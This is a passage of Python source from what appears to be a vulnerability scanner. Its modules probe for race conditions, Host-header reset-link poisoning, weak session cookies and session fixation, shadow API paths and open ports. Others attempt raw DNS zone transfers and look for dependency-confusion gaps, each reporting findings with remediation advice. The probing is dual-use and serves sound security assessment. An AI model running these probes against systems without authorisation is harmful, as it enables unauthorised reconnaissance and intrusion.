    await _progress(progress_callback, "analyze-success-count", 0.8)

    statuses = [r.status_code for r in responses if r is not None]
    success_count = sum(1 for s in statuses if s in success_statuses)

    findings: List[Dict[str, Any]] = []
    if success_count > 1:
        findings.append(_finding(
            "race-condition", "race-condition-multiple-success",
            f"{success_count} of {concurrency} concurrent requests succeeded (expected at most 1)",
            "high", "medium", "Race Condition",
            f"Firing {concurrency} concurrent {method} requests at {target_url} resulted in {success_count} "
            "successful responses, suggesting the endpoint does not properly serialize/lock this operation "
            "(a TOCTOU race condition, e.g. exploitable for coupon-reuse or double-spend abuse).",
            {"target": target_url, "concurrency": concurrency, "success_count": success_count, "statuses": statuses},
            "Use database-level locking (SELECT ... FOR UPDATE), atomic increment/decrement operations, "
            "or idempotency keys to serialize state-changing operations under concurrent load.",
        ))

    await _progress(progress_callback, "finalize", 0.95)
    await http_client.close()

    if not findings:
        findings.append(_finding(
            "race-condition", "no-race-condition-found",
            "No race condition detected",
            "info", "medium", "Race Condition",
            f"Firing {concurrency} concurrent requests at {target_url} resulted in at most 1 success "
            f"({success_count} succeeded), consistent with proper request serialization.",
            {"target": target_url, "concurrency": concurrency, "success_count": success_count},
            "No action required.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"target": target_url, "concurrency": concurrency, "success_count": success_count},
    }


# ─────────────────────────── password-reset-flow ───────────────────────────

async def run_password_reset_flow(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Checks common password-reset flow weaknesses: whether the reset-link
    generation endpoint reflects an attacker-controlled Host header into
    the generated link (host-header-injection -> reset-link-poisoning), and
    - if two consecutively-issued sample tokens are provided - whether the
    tokens look sequential/predictable rather than cryptographically random.
    """
    from siorf.utils.http_client import HTTPClient

    await _progress(progress_callback, "identify-reset-endpoint", 0.1)
    reset_url = str(config.get("reset_request_url") or target)
    email_field = str(config.get("email_field", "email"))
    test_email = str(config.get("test_email", "siorf-probe@example.invalid"))
    poison_host = "siorf-host-poison-probe.invalid"

    http_client = HTTPClient(config={})
    findings: List[Dict[str, Any]] = []

    await _progress(progress_callback, "test-host-header-injection", 0.4)
    try:
        resp = await http_client.post(
            reset_url, data={email_field: test_email}, headers={"Host": poison_host, "X-Forwarded-Host": poison_host},
        )
        body = (resp.body or b"")[:2000].decode("utf-8", errors="ignore")
        if poison_host in body:
            findings.append(_finding(
                "password-reset-flow", "host-header-reset-link-poisoning",
                "Password-reset link generation reflects an attacker-controlled Host header",
                "critical", "high", "Authentication",
                f"Submitting a password-reset request to {reset_url} with Host/X-Forwarded-Host set to "
                f"'{poison_host}' caused that value to appear in the response, indicating the reset-link "
                "generation logic trusts the Host header - allowing an attacker to poison the reset link "
                "sent to a victim's email and capture their reset token.",
                {"reset_url": reset_url, "poison_host": poison_host},
                "Generate reset links using a server-configured canonical domain, never the request's Host "
                "header. Validate/allowlist the Host header at the edge regardless.",
            ))
    except Exception as exc:  # noqa: BLE001
        logger.debug("password-reset host-header probe failed: %s", exc)

    await _progress(progress_callback, "check-token-predictability", 0.7)
    sample_tokens = config.get("sample_tokens")
    if isinstance(sample_tokens, list) and len(sample_tokens) >= 2:
        t1, t2 = str(sample_tokens[0]), str(sample_tokens[1])
        both_numeric = t1.isdigit() and t2.isdigit()
        short_token = len(t1) < 20
        if both_numeric:
            try:
                delta = abs(int(t2) - int(t1))
                if delta < 1000:
                    findings.append(_finding(
                        "password-reset-flow", "predictable-numeric-token",
                        "Password-reset tokens appear to be small sequential/numeric values",
                        "high", "medium", "Authentication",
                        f"Two consecutively-issued reset tokens ('{t1}', '{t2}') differ by only {delta}, "
                        "suggesting a predictable/sequential token generator rather than a cryptographically "
                        "random one.",
                        {"token_a": t1, "token_b": t2, "delta": delta},
                        "Generate reset tokens using a cryptographically secure random generator "
                        "(e.g. secrets.token_urlsafe(32) in Python) with sufficient entropy (>=128 bits).",
                    ))
            except ValueError:
                pass
        elif short_token:
            findings.append(_finding(
                "password-reset-flow", "short-token-length",
                f"Password-reset token is short ({len(t1)} characters)",
                "medium", "medium", "Authentication",
                f"Sample reset token '{t1}' is only {len(t1)} characters, which may not provide enough "
                "entropy to resist brute-force guessing depending on the character set used.",
                {"token_sample_length": len(t1)},
                "Use a token with at least 128 bits of entropy (e.g. 32+ random bytes, URL-safe base64 encoded).",
            ))
    else:
        findings.append(_finding(
            "password-reset-flow", "token-predictability-not-tested",
            "Token predictability test skipped (fewer than 2 sample tokens provided)",
            "info", "high", "Authentication",
            "Provide config.sample_tokens as a list of 2+ consecutively-issued reset tokens to test for "
            "predictability/sequential patterns.",
            {},
            "Provide sample tokens to enable this check.",
        ))

    await _progress(progress_callback, "finalize", 0.95)
    await http_client.close()

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"reset_url": reset_url, "token_predictability_tested": isinstance(sample_tokens, list) and len(sample_tokens) >= 2},
    }


# ─────────────────────────── session-management ───────────────────────────

def _shannon_entropy_bits_per_char(s: str) -> float:
    import math
    if not s:
        return 0.0
    freq: Dict[str, int] = {}
    for ch in s:
        freq[ch] = freq.get(ch, 0) + 1
    length = len(s)
    entropy = -sum((count / length) * math.log2(count / length) for count in freq.values())
    return entropy


async def run_session_management(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Checks session-cookie hardening (Secure/HttpOnly/SameSite flags),
    session-token entropy (Shannon entropy per character x length as a
    proxy for guessability), and session-fixation (whether a pre-set
    session cookie is honored post-login rather than being rotated).
    """
    from siorf.utils.http_client import HTTPClient

    await _progress(progress_callback, "fetch-session-cookie", 0.15)
    target_url = str(config.get("target_url") or target)
    session_cookie_name = str(config.get("session_cookie_name", "session"))

    http_client = HTTPClient(config={})
    findings: List[Dict[str, Any]] = []

    try:
        resp = await http_client.get(target_url)
    except Exception as exc:  # noqa: BLE001
        await http_client.close()
        return {
            "findings": [_finding(
                "session-management", "target-unreachable", "Target was not reachable",
                "info", "high", "Session Management", f"Could not fetch {target_url}: {exc}",
                {"target": target_url, "error": str(exc)}, "Verify the target is reachable.",
            )],
            "statistics": _statistics([]),
            "execution_summary": {"target": target_url},
        }

    set_cookie_headers = [v for k, v in (resp.headers or {}).items() if k.lower() == "set-cookie"]
    set_cookie_combined = "\n".join(set_cookie_headers) if isinstance(set_cookie_headers, list) else str(set_cookie_headers)

    await _progress(progress_callback, "check-cookie-flags", 0.4)
    session_cookie_line = next((line for line in set_cookie_combined.split("\n") if session_cookie_name.lower() in line.lower()), None)
    if session_cookie_line:
        missing_flags = []
        if "secure" not in session_cookie_line.lower():
            missing_flags.append("Secure")
        if "httponly" not in session_cookie_line.lower():
            missing_flags.append("HttpOnly")
        if "samesite" not in session_cookie_line.lower():
            missing_flags.append("SameSite")
        if missing_flags:
            findings.append(_finding(
                "session-management", "missing-cookie-flags",
                f"Session cookie is missing hardening flag(s): {', '.join(missing_flags)}",
                "medium" if "HttpOnly" in missing_flags or "Secure" in missing_flags else "low", "high", "Session Management",
                f"The '{session_cookie_name}' cookie set by {target_url} is missing: {', '.join(missing_flags)}.",
                {"target": target_url, "cookie_name": session_cookie_name, "missing_flags": missing_flags},
                "Set Secure (HTTPS-only), HttpOnly (no JS access), and SameSite=Lax/Strict on all session cookies.",
            ))

        await _progress(progress_callback, "check-token-entropy", 0.6)
        match = re.search(rf'{re.escape(session_cookie_name)}=([^;]+)', session_cookie_line, re.IGNORECASE)
        if match:
            token_value = match.group(1)
            entropy_per_char = _shannon_entropy_bits_per_char(token_value)
            estimated_bits = entropy_per_char * len(token_value)
            if estimated_bits < 64:
                findings.append(_finding(
                    "session-management", "low-entropy-session-token",
                    f"Session token has low estimated entropy (~{estimated_bits:.0f} bits)",
                    "high", "low", "Session Management",
                    f"The session token for {target_url} is estimated at ~{estimated_bits:.0f} bits of entropy "
                    f"(length={len(token_value)}, ~{entropy_per_char:.2f} bits/char), below the recommended "
                    "128-bit minimum for session identifiers. This is a heuristic estimate from a single sample, "
                    "not a rigorous randomness test.",
                    {"target": target_url, "token_length": len(token_value), "estimated_bits": round(estimated_bits, 1)},
                    "Generate session tokens using a cryptographically secure random generator with at least "
                    "128 bits of entropy.",
                ))

    await _progress(progress_callback, "check-session-fixation", 0.8)
    login_url = config.get("login_url")
    if login_url and session_cookie_line:
        fixed_cookie_value = "siorf-fixation-probe-" + uuid.uuid4().hex[:16]
        try:
            login_resp = await http_client.post(
                str(login_url), data=config.get("login_credentials") or {},
                headers={"Cookie": f"{session_cookie_name}={fixed_cookie_value}"},
            )
            post_login_cookies = "\n".join(v for k, v in (login_resp.headers or {}).items() if k.lower() == "set-cookie")
            if fixed_cookie_value not in post_login_cookies and session_cookie_name.lower() not in post_login_cookies.lower():
                pass  # cookie was rotated (a new Set-Cookie without the fixed value, or none at all) - good
            elif fixed_cookie_value in post_login_cookies:
                findings.append(_finding(
                    "session-management", "session-fixation",
                    "Pre-set session cookie was honored after login (session fixation)",
                    "high", "medium", "Session Management",
                    f"Logging in to {login_url} while presenting a pre-set, attacker-chosen session cookie "
                    "value resulted in that same value still being active post-login, rather than the server "
                    "issuing a fresh session ID on authentication.",
                    {"login_url": str(login_url)},
                    "Regenerate the session ID immediately upon successful authentication (session ID rotation), "
                    "invalidating any pre-authentication session value.",
                ))
        except Exception as exc:  # noqa: BLE001
            logger.debug("session-fixation probe failed: %s", exc)
    else:
        findings.append(_finding(
            "session-management", "fixation-test-not-configured",
            "Session-fixation test skipped (no login_url provided)",
            "info", "high", "Session Management",
            "Provide config.login_url (and optionally config.login_credentials) to test whether a "
            "pre-set session cookie is honored after authentication.",
            {},
            "Provide login_url to enable this check.",
        ))

    await _progress(progress_callback, "finalize", 0.95)
    await http_client.close()

    if not findings:
        findings.append(_finding(
            "session-management", "session-hardening-checked",
            "Session cookie checked without reportable issues",
            "info", "medium", "Session Management",
            f"Session cookie handling for {target_url} was checked without finding missing flags or "
            "low-entropy tokens.",
            {"target": target_url},
            "No action required.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"target": target_url, "cookie_found": bool(session_cookie_line)},
    }


# ─────────────────────────── shadow-api-discovery ───────────────────────────

_SHADOW_API_VERSION_PATTERNS = ["v1", "v2", "v3", "v0", "internal", "admin", "beta", "staging", "test", "dev", "legacy"]


async def run_shadow_api_discovery(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Given a known API base path, probes for sibling version/environment
    prefixes (v0, internal, admin, beta, legacy, etc.) that may expose an
    undocumented/deprecated shadow API with weaker controls than the
    documented current version.
    """
    from siorf.utils.http_client import HTTPClient

    await _progress(progress_callback, "identify-api-base", 0.1)
    target_url = str(config.get("target_url") or target).rstrip("/")
    parsed = urlparse(target_url)
    path_parts = [p for p in parsed.path.split("/") if p]

    known_version = next((p for p in path_parts if re.match(r"^v\d+$", p, re.IGNORECASE)), None)
    base_before_version = target_url
    if known_version:
        idx = target_url.rfind(f"/{known_version}")
        base_before_version = target_url[:idx]

    http_client = HTTPClient(config={})
    findings: List[Dict[str, Any]] = []

    await _progress(progress_callback, "probe-sibling-versions", 0.5)
    baseline_status = None
    try:
        baseline_resp = await http_client.get(target_url)
        baseline_status = baseline_resp.status_code
    except Exception as exc:  # noqa: BLE001
        logger.debug("shadow-api baseline probe failed: %s", exc)

    remainder = target_url[len(base_before_version) + len(f"/{known_version}"):] if known_version else ""
    discovered = []
    for candidate in _SHADOW_API_VERSION_PATTERNS:
        if candidate == known_version:
            continue
        candidate_url = f"{base_before_version}/{candidate}{remainder}"
        try:
            resp = await http_client.get(candidate_url)
            if resp.status_code < 400 and resp.status_code != 404:
                discovered.append({"url": candidate_url, "status": resp.status_code, "prefix": candidate})
        except Exception as exc:  # noqa: BLE001
            logger.debug("shadow-api probe failed for %s: %s", candidate_url, exc)
            continue

    await _progress(progress_callback, "classify-findings", 0.85)
    for d in discovered:
        risk_prefixes = {"internal", "admin", "beta", "staging", "test", "dev", "legacy", "v0"}
        severity = "high" if d["prefix"] in risk_prefixes else "medium"
        findings.append(_finding(
            "shadow-api-discovery", f"shadow-api-{d['prefix']}",
            f"Undocumented sibling API path responds: /{d['prefix']}",
            severity, "medium", "API",
            f"{d['url']} responded with status {d['status']}, suggesting an undocumented/alternate-version "
            f"API path exists alongside the known API at {target_url}. Shadow APIs often have weaker "
            "authentication, rate-limiting, or input validation than the documented current version.",
            {"discovered_url": d["url"], "status": d["status"], "known_api_url": target_url},
            "Inventory and either decommission or apply the same security controls to all discovered API "
            "versions/environments; do not leave undocumented paths reachable in production.",
        ))

    await _progress(progress_callback, "finalize", 0.95)
    await http_client.close()

    if not findings:
        findings.append(_finding(
            "shadow-api-discovery", "no-shadow-api-found",
            "No undocumented sibling API paths found",
            "info", "medium", "API",
            f"Probed {len(_SHADOW_API_VERSION_PATTERNS) - (1 if known_version else 0)} sibling version/"
            f"environment prefix(es) alongside {target_url}; none responded successfully.",
            {"target": target_url, "known_version": known_version},
            "No action required.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"target": target_url, "known_version": known_version, "baseline_status": baseline_status, "prefixes_tested": len(_SHADOW_API_VERSION_PATTERNS)},
    }


# ─────────────────────────── port-scan ───────────────────────────

async def run_port_scan(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Wire the existing PortScanner (siorf/recon/port_scanner.py) - a
    bounded-concurrency async TCP connect-scan requiring no elevated
    privileges and no new dependency - into scanner_modules.
    """
    import socket as socket_module

    from siorf.recon.port_scanner import PortScanner

    await _progress(progress_callback, "resolve-host", 0.1)
    host = str(config.get("target_host") or target).strip()
    host = host.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0]

    try:
        ip = socket_module.gethostbyname(host)
    except Exception as exc:  # noqa: BLE001
        return {
            "findings": [_finding(
                "port-scan", "dns-resolution-failed", "Could not resolve target hostname",
                "info", "high", "Network Recon", f"DNS resolution for '{host}' failed: {exc}",
                {"host": host, "error": str(exc)}, "Verify the hostname is correct and resolvable.",
            )],
            "statistics": _statistics([]),
            "execution_summary": {"host": host, "resolved": False},
        }

    await _progress(progress_callback, "scan-ports", 0.3)
    scanner = PortScanner(config={
        "port_scan_concurrency": int(config.get("concurrency", 50)),
        "port_connect_timeout": float(config.get("connect_timeout", 2.0)),
        "port_list": config.get("port_list", "top100"),
    })
    results = await scanner.scan(ip, host=host)

    await _progress(progress_callback, "classify-exposure", 0.8)
    findings: List[Dict[str, Any]] = []
    sensitive_ports = {21, 23, 445, 3306, 3389, 5432, 6379, 9200, 27017, 5900}
    for r in results:
        severity = "medium" if r.port in sensitive_ports else "info"
        findings.append(_finding(
            "port-scan", f"open-port-{r.port}",
            f"Open port {r.port}" + (f" ({r.service_guess})" if r.service_guess else ""),
            severity, "high", "Network Recon",
            f"{host} ({ip}) has port {r.port} open" + (f", identified as {r.service_guess}" if r.service_guess else "") + ".",
            {"host": host, "ip": ip, "port": r.port, "service_guess": r.service_guess},
            "Close unnecessary open ports; restrict sensitive services (databases, admin panels, RDP/SSH) "
            "to a VPN or allowlisted IP ranges rather than exposing them publicly.",
        ))

    await _progress(progress_callback, "finalize", 0.95)

    if not findings:
        findings.append(_finding(
            "port-scan", "no-open-ports-found",
            "No open ports found in the scanned range",
            "info", "medium", "Network Recon",
            f"Scanned {len(scanner.ports)} port(s) on {host} ({ip}); none were open.",
            {"host": host, "ip": ip, "ports_scanned": len(scanner.ports)},
            "No action required.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"host": host, "ip": ip, "ports_scanned": len(scanner.ports), "ports_open": len(results)},
    }


# ─────────────────────────── dns-zone-transfer ───────────────────────────

async def run_dns_zone_transfer(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Attempt an authoritative AXFR (zone transfer) against each of the
    domain's nameservers - a misconfigured DNS server that allows AXFR from
    arbitrary clients leaks the entire zone (every subdomain/record) to
    anyone who asks, which is a real and still-common misconfiguration.
    """
    import asyncio as asyncio_module
    import socket as socket_module
    import struct

    await _progress(progress_callback, "resolve-nameservers", 0.15)
    domain = str(config.get("domain") or target).strip().rstrip(".")

    # No DNS library (dnspython) is a project dependency, so NS records are
    # resolved via the same public DNS-over-HTTPS resolver already used
    # elsewhere in this codebase (dns.google), rather than adding a new
    # dependency or hand-rolling a full DNS client for this one lookup.
    import aiohttp

    nameservers: List[str] = []
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
            async with session.get("https://dns.google/resolve", params={"name": domain, "type": "NS"}) as resp:
                data = await resp.json(content_type=None)
                nameservers = [a.get("data", "").rstrip(".") for a in (data.get("Answer") or []) if a.get("type") == 2]
    except Exception as exc:  # noqa: BLE001
        logger.debug("dns-zone-transfer NS lookup failed: %s", exc)

    findings: List[Dict[str, Any]] = []
    if not nameservers:
        findings.append(_finding(
            "dns-zone-transfer", "no-nameservers-found",
            "Could not resolve nameservers for domain",
            "info", "high", "DNS", f"No NS records found for {domain} via DNS-over-HTTPS lookup.",
            {"domain": domain}, "Verify the domain is correct and has published NS records.",
        ))
        return {"findings": findings, "statistics": _statistics(findings), "execution_summary": {"domain": domain, "nameservers_found": 0}}

    await _progress(progress_callback, "attempt-axfr", 0.5)

    def _try_axfr(ns_host: str, zone: str) -> Dict[str, Any]:
        """Build and send a raw AXFR (TCP, qtype=252) DNS query by hand -
        no dnspython dependency is installed in this project."""
        try:
            ns_ip = socket_module.gethostbyname(ns_host)
            qname_parts = zone.split(".")
            qname = b"".join(struct.pack("B", len(p)) + p.encode() for p in qname_parts if p) + b"\x00"
            header = struct.pack(">HHHHHH", 0x1337, 0x0000, 1, 0, 0, 0)
            question = qname + struct.pack(">HH", 252, 1)  # QTYPE=AXFR(252), QCLASS=IN(1)
            msg = header + question
            with socket_module.create_connection((ns_ip, 53), timeout=6) as sock:
                sock.sendall(struct.pack(">H", len(msg)) + msg)
                sock.settimeout(6)
                length_bytes = sock.recv(2)
                if len(length_bytes) < 2:
                    return {"transferable": False, "records": 0}
                resp_len = struct.unpack(">H", length_bytes)[0]
                received = b""
                while len(received) < resp_len:
                    chunk = sock.recv(min(4096, resp_len - len(received)))
                    if not chunk:
                        break
                    received += chunk
                # A transfer that returns more than a minimal REFUSED/error
                # response (which is typically just header + question,
                # ~<40 bytes with ANCOUNT=0) indicates the server sent zone
                # records back. This is a coarse signal, not a full parse.
                ancount = struct.unpack(">H", received[6:8])[0] if len(received) >= 8 else 0
                return {"transferable": ancount > 0, "records": ancount}
        except Exception as exc:  # noqa: BLE001
            return {"transferable": False, "records": 0, "error": str(exc)}

    for ns in nameservers[: int(config.get("max_nameservers_tested", 5))]:
        result = await asyncio_module.to_thread(_try_axfr, ns, domain)
        if result.get("transferable"):
            findings.append(_finding(
                "dns-zone-transfer", f"axfr-allowed-{ns}",
                f"Zone transfer (AXFR) is allowed from nameserver {ns}",
                "critical", "high", "DNS",
                f"Nameserver {ns} for {domain} responded to an AXFR request with {result['records']} "
                "record(s), meaning the entire DNS zone (every subdomain/record) can be enumerated by "
                "any client without authorization.",
                {"domain": domain, "nameserver": ns, "records_returned": result["records"]},
                "Restrict AXFR to authorized secondary nameservers only (allowlist by IP), or disable "
                "zone transfers entirely if not needed.",
            ))

    await _progress(progress_callback, "finalize", 0.95)

    if not findings:
        findings.append(_finding(
            "dns-zone-transfer", "axfr-not-allowed",
            "Zone transfer (AXFR) is not allowed",
            "info", "medium", "DNS",
            f"Tested AXFR against {len(nameservers[: int(config.get('max_nameservers_tested', 5))])} "
            f"nameserver(s) for {domain}; none permitted zone transfer.",
            {"domain": domain, "nameservers_tested": nameservers},
            "No action required.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"domain": domain, "nameservers_found": len(nameservers), "nameservers_tested": min(len(nameservers), int(config.get("max_nameservers_tested", 5)))},
    }


# ─────────────────────────── certificate-transparency-monitor ───────────────────────────

async def run_certificate_transparency_monitor(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Wire the existing crt.sh-backed CT log lookup (SubdomainEnumerator's
    _crt_sh_candidates, siorf/recon/subdomain_enum.py) into scanner_modules
    to surface newly-issued certificates for subdomains not previously
    known/inventoried - useful for catching shadow IT / forgotten staging
    environments as soon as a cert is issued for them.
    """
    from siorf.recon.subdomain_enum import SubdomainEnumerator

    await _progress(progress_callback, "query-ct-logs", 0.2)
    domain = str(config.get("domain") or target).strip()
    known_subdomains = set(s.strip().lower().rstrip(".") for s in (config.get("known_subdomains") or []))

    enumerator = SubdomainEnumerator(config={})

    try:
        ct_candidates = await enumerator._crt_sh_candidates(domain)  # noqa: SLF001 - reusing the CT-lookup half only, not the full recursive DNS-resolving enumerate()
    except Exception as exc:  # noqa: BLE001
        return {
            "findings": [_finding(
                "certificate-transparency-monitor", "ct-lookup-failed",
                "Certificate Transparency log lookup failed",
                "info", "high", "Recon", f"crt.sh lookup for {domain} failed: {exc}",
                {"domain": domain, "error": str(exc)}, "Retry later; crt.sh may be rate-limiting or unavailable.",
            )],
            "statistics": _statistics([]),
            "execution_summary": {"domain": domain, "ct_lookup_succeeded": False},
        }

    await _progress(progress_callback, "diff-against-known", 0.6)
    new_subdomains = sorted(c for c in ct_candidates if c.lower().rstrip(".") not in known_subdomains)

    await _progress(progress_callback, "classify-findings", 0.85)
    findings: List[Dict[str, Any]] = []
    risk_markers = ("staging", "dev", "test", "internal", "admin", "beta", "uat", "preprod")
    for sub in new_subdomains:
        is_risky = any(marker in sub.lower() for marker in risk_markers)
        findings.append(_finding(
            "certificate-transparency-monitor", f"new-cert-subdomain-{sub}",
            f"New certificate issued for previously-unknown subdomain: {sub}",
            "medium" if is_risky else "info", "high", "Recon",
            f"A Certificate Transparency log entry exists for '{sub}', which is not in the known-subdomain "
            f"inventory." + (" This subdomain name suggests a non-production environment that may be less "
            "hardened than production." if is_risky else ""),
            {"domain": domain, "subdomain": sub, "risk_marker_matched": is_risky},
            "Inventory this subdomain and apply the same security review as production assets, or "
            "decommission it if no longer needed.",
        ))

    await _progress(progress_callback, "finalize", 0.95)

    if not findings:
        findings.append(_finding(
            "certificate-transparency-monitor", "no-new-subdomains-found",
            "No new subdomains found in CT logs",
            "info", "medium", "Recon",
            f"Found {len(ct_candidates)} subdomain(s) in CT logs for {domain}, all already in the "
            "known-subdomain inventory provided.",
            {"domain": domain, "total_ct_entries": len(ct_candidates)},
            "No action required.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"domain": domain, "total_ct_entries": len(ct_candidates), "new_subdomains_found": len(new_subdomains)},
    }


# ─────────────────────────── dependency-confusion ───────────────────────────

async def run_dependency_confusion(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Extracts internal-looking package names from a manifest (private/
    scoped packages with no public-registry presence) and checks whether an
    identically-named public package already exists on npm/PyPI - if not,
    an attacker could publish a malicious package under that name and have
    it silently pulled by a misconfigured build (dependency confusion).
    """
    import zipfile
    from io import BytesIO

    import aiohttp

    await _progress(progress_callback, "scan-manifests", 0.1)
    path = _require_zip_path(target, config, "source_archive", "dependency-confusion")
    zip_bytes = path.read_bytes()

    internal_package_names: List[Dict[str, str]] = []
    try:
        with zipfile.ZipFile(BytesIO(zip_bytes)) as zf:
            for info in zf.infolist():
                if info.is_dir() or info.file_size > 2 * 1024 * 1024:
                    continue
                basename = info.filename.rsplit("/", 1)[-1].lower()
                if basename == "package.json":
                    try:
                        data = json.loads(zf.read(info).decode("utf-8", errors="replace"))
                    except Exception:  # noqa: BLE001
                        continue
                    for dep_name in list((data.get("dependencies") or {}).keys()) + list((data.get("devDependencies") or {}).keys()):
                        if not dep_name.startswith("@") and ("internal" in dep_name.lower() or "-corp" in dep_name.lower() or "-private" in dep_name.lower()):
                            internal_package_names.append({"name": dep_name, "ecosystem": "npm", "manifest": info.filename})
                elif basename == "requirements.txt":
                    text = zf.read(info).decode("utf-8", errors="replace")
                    for line in text.splitlines():
                        pkg = re.split(r"[=<>~!\[\s]", line.strip())[0]
                        if pkg and ("internal" in pkg.lower() or "-corp" in pkg.lower() or "-private" in pkg.lower()):
                            internal_package_names.append({"name": pkg, "ecosystem": "PyPI", "manifest": info.filename})
    except zipfile.BadZipFile as exc:
        raise ValueError(f"Invalid zip file: {exc}") from exc

    await _progress(progress_callback, "check-public-registries", 0.5)
    findings: List[Dict[str, Any]] = []

    if not internal_package_names:
        findings.append(_finding(
            "dependency-confusion", "no-internal-package-names-found",
            "No internal-looking package names found in manifests",
            "info", "medium", "Supply Chain",
            f"Scanned manifests in {path.name}; no package names matching internal-naming heuristics "
            "(containing 'internal', '-corp', '-private') were found. Note: this heuristic only catches "
            "package names that hint at internal-only status - a private package with an innocuous public-"
            "sounding name would not be flagged.",
            {"manifest_checked": path.name},
            "No action required for detected heuristic matches; manually audit private-registry package "
            "names for public-registry squatting regardless.",
        ))
    else:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as session:
            for pkg in internal_package_names[: int(config.get("max_packages_checked", 30))]:
                registry_url = (
                    f"https://registry.npmjs.org/{quote(pkg['name'], safe='')}" if pkg["ecosystem"] == "npm"
                    else f"https://pypi.org/pypi/{quote(pkg['name'], safe='')}/json"
                )
                try:
                    async with session.get(registry_url) as resp:
                        exists_publicly = resp.status == 200
                except Exception as exc:  # noqa: BLE001
                    logger.debug("dependency-confusion registry check failed for %s: %s", pkg["name"], exc)
                    continue

                if not exists_publicly:
                    findings.append(_finding(
                        "dependency-confusion", f"unclaimed-package-{pkg['ecosystem']}-{pkg['name']}",
                        f"Internal-looking package '{pkg['name']}' ({pkg['ecosystem']}) is not registered publicly",
                        "high", "medium", "Supply Chain",
                        f"Package '{pkg['name']}' is declared as a dependency in {pkg['manifest']} but does "
                        f"not exist on the public {pkg['ecosystem']} registry. If your build tooling falls back "
                        "to the public registry (or doesn't scope this package to a private registry), an "
                        "attacker could publish a malicious package under this exact name.",
                        {"package": pkg["name"], "ecosystem": pkg["ecosystem"], "manifest": pkg["manifest"]},
                        f"Claim/reserve this name on the public {pkg['ecosystem']} registry (even as an empty "
                        "placeholder), or configure your package manager to scope this package strictly to "
                        "your private registry (npm scopes, pip --index-url with no fallback).",
                    ))

    await _progress(progress_callback, "finalize", 0.95)

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"internal_package_names_found": len(internal_package_names), "manifest_types_supported": ["package.json", "requirements.txt"]},
    }


# ─────────────────────────── compliance-evidence-deep ───────────────────────────

_PCI_DSS_CONTROL_MAP = {
    "missing_security_headers": ["PCI-DSS 6.5.10", "PCI-DSS 6.6"],
    "weak_tls_version": ["PCI-DSS 4.1", "PCI-DSS 2.3"],
    "sql": ["PCI-DSS 6.5.1"],
    "xss": ["PCI-DSS 6.5.7"],
    "cross_site_scripting": ["PCI-DSS 6.5.7"],
    "secret": ["PCI-DSS 3.4", "PCI-DSS 8.2.1"],
    "no-mfa": ["PCI-DSS 8.3"],
    "public-s3-bucket": ["PCI-DSS 1.3.1", "PCI-DSS 7.1"],
    "open-security-group": ["PCI-DSS 1.2.1", "PCI-DSS 1.3.1"],
}
_HIPAA_CONTROL_MAP = {
    "missing_security_headers": ["HIPAA 164.312(e)(1)"],
    "weak_tls_version": ["HIPAA 164.312(e)(1) - Transmission Security"],
    "secret": ["HIPAA 164.312(a)(2)(iv) - Encryption/Decryption"],
    "no-mfa": ["HIPAA 164.312(d) - Person or Entity Authentication"],
    "public-s3-bucket": ["HIPAA 164.312(a)(1) - Access Control"],
    "sql": ["HIPAA 164.312(c)(1) - Integrity"],
}
_SOC2_CONTROL_MAP = {
    "missing_security_headers": ["SOC2 CC6.1 - Logical Access"],
    "weak_tls_version": ["SOC2 CC6.7 - Transmission Confidentiality"],
    "secret": ["SOC2 CC6.1", "SOC2 CC6.6"],
    "no-mfa": ["SOC2 CC6.1 - Multi-factor Authentication"],
    "public-s3-bucket": ["SOC2 CC6.1 - Access Restriction"],
    "sql": ["SOC2 CC6.8 - Prevention of Unauthorized Software"],
}
_FRAMEWORK_MAPS = {"pci-dss": _PCI_DSS_CONTROL_MAP, "hipaa": _HIPAA_CONTROL_MAP, "soc2": _SOC2_CONTROL_MAP}


async def run_compliance_evidence_deep(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Maps a supplied list of findings (from any other scanner_modules run,
    identified by category/id substring matching) to specific PCI-DSS,
    HIPAA, or SOC2 control citations, generating framework-specific
    evidence language. This is narrower and more specific than the generic
    ASVS/CWE/CAPEC mapping in compliance-mapper - no built-in PCI/HIPAA/
    SOC2 control-mapping existed anywhere in the codebase before this.

    Input findings must be supplied via config.findings (a list of finding
    dicts, e.g. copied from a prior scan's results) - this module does not
    itself run any scan.
    """
    await _progress(progress_callback, "select-findings", 0.1)
    framework = str(config.get("framework", "pci-dss")).lower()
    input_findings = config.get("findings")
    if not isinstance(input_findings, list) or not input_findings:
        return {
            "findings": [_finding(
                "compliance-evidence-deep", "no-input-findings",
                "No input findings provided",
                "info", "high", "Compliance",
                "Provide config.findings (a list of finding dicts from prior scan results) to generate "
                f"{framework.upper()} control-mapped evidence.",
                {"framework": framework}, "Provide findings to enable control mapping.",
            )],
            "statistics": _statistics([]),
            "execution_summary": {"framework": framework, "input_findings_provided": False},
        }

    control_map = _FRAMEWORK_MAPS.get(framework)
    if control_map is None:
        return {
            "findings": [_finding(
                "compliance-evidence-deep", f"framework-not-supported-{framework}",
                f"Framework '{framework}' is not supported",
                "info", "high", "Compliance",
